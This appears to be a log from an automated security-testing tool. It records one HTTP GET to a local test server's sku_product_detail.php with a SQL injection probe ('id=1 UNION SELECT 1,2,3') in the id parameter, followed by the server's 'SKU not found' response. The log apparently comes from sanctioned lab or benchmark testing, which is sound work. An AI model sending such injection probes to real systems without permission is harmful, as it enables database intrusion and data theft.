# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: probe_sku_product_detail_sqli_
- **Call ID**: 3EeadIU7OXagl4XCyWyr6qsxIK7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1 UNION SELECT 1,2,3
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (219 bytes):
GET /sku_product_detail.php?id=1+UNION+SELECT+1%2C2%2C3 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 312ns, connect: 566.257µs, server: 26.562298ms, total: 27.452236ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:219] saved to /home/djx/yakit-projects/temp/http-request-2690654693.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-1155869898.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 02:52:55 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
